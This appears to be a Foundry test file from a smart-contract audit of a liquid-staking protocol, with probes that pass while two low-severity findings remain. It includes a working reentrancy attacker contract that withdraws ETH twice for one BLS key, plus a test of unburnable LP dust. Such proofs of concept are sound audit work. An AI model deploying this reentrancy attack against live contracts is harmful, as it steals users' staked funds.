pragma solidity ^0.8.13;

// SPDX-License-Identifier: MIT

import { TestUtils, MockAccountManager } from "../utils/TestUtils.sol";
import { MockLiquidStakingManager } from "../../contracts/testing/liquid-staking/MockLiquidStakingManager.sol";
import { MockSavETHVault } from "../../contracts/testing/liquid-staking/MockSavETHVault.sol";
import { MockStakingFundsVault } from "../../contracts/testing/liquid-staking/MockStakingFundsVault.sol";
import { LPToken } from "../../contracts/liquid-staking/LPToken.sol";

contract ReentrantRunner {
    MockLiquidStakingManager m; bytes key; uint256 n;
    constructor(MockLiquidStakingManager _m) { m = _m; }
    function register(bytes[] memory keys, address rep) external payable {
        m.registerBLSPublicKeys{value: msg.value}(keys, keys, rep);
    }
    function withdraw(bytes memory _key) external { key = _key; m.withdrawETHForKnot(address(this), _key); }
    receive() external payable { if (n++ == 0) m.withdrawETHForKnot(address(this), key); }
}

/// Seen-list probes (low severity): these PASS while the behaviour exists.
contract ReviewCSeenTest is TestUtils {
    function setUp() public {
        vm.startPrank(accountFive);
        factory = createMockLSDNFactory();
        vm.stopPrank();
        manager = deployNewLiquidStakingNetwork(factory, admin, false, "LSDN");
        savETHVault = MockSavETHVault(address(manager.savETHVault()));
        stakingFundsVault = MockStakingFundsVault(payable(address(manager.stakingFundsVault())));
    }

    // C-S01: withdrawETHForKnot bans the key only after the external call; a contract node runner
    // re-enters and withdraws twice for one key, leaving its other key unbanned with 0 ETH backing.
    function test_S01_withdrawETHForKnotReentrancy() public {
        ReentrantRunner r = new ReentrantRunner(manager);
        vm.deal(address(this), 8 ether);
        r.register{value: 8 ether}(getBytesArrayFromBytes(blsPubKeyOne, blsPubKeyTwo), accountFour);
        MockAccountManager(factory.accountMan()).setLifecycleStatus(blsPubKeyOne, 1);
        MockAccountManager(factory.accountMan()).setLifecycleStatus(blsPubKeyTwo, 1);
        r.withdraw(blsPubKeyOne);
        assertEq(address(r).balance, 8 ether);
        assertEq(manager.isBLSPublicKeyBanned(blsPubKeyTwo), false);
        assertEq(manager.smartWalletOfNodeRunner(address(r)).balance, 0);
    }

    // C-S02: an LP balance below MIN_STAKING_AMOUNT can never be burnt (last holder dust is stuck)
    function test_S02_dustBelowMinCannotBeBurnt() public {
        registerSingleBLSPubKey(accountOne, blsPubKeyOne, accountFour);
        vm.deal(accountTwo, 0.0015 ether);
        depositIntoDefaultSavETHVault(accountTwo, blsPubKeyOne, 0.0015 ether);
        vm.warp(block.timestamp + 1 hours);
        LPToken lp = savETHVault.lpTokenForKnot(blsPubKeyOne);
        vm.startPrank(accountTwo);
        savETHVault.burnLPToken(lp, 0.001 ether);
        vm.expectRevert(bytes("Amount cannot be zero"));
        savETHVault.burnLPToken(lp, 0.0005 ether);
        vm.stopPrank();
        assertEq(lp.balanceOf(accountTwo), 0.0005 ether);
    }
}
